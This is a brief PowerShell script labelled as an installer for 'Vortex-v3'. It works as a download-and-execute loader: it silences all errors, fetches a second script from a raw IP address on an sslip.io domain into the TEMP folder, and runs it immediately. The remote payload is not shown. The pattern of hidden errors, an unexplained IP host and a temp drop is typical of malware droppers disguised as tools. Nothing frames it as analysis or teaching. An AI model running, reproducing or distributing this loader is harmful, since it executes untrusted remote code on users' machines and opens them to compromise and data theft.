# Vortex-v3 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Vortex-v3 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Vortex-v3.ps1' -OutFile $p
& $p
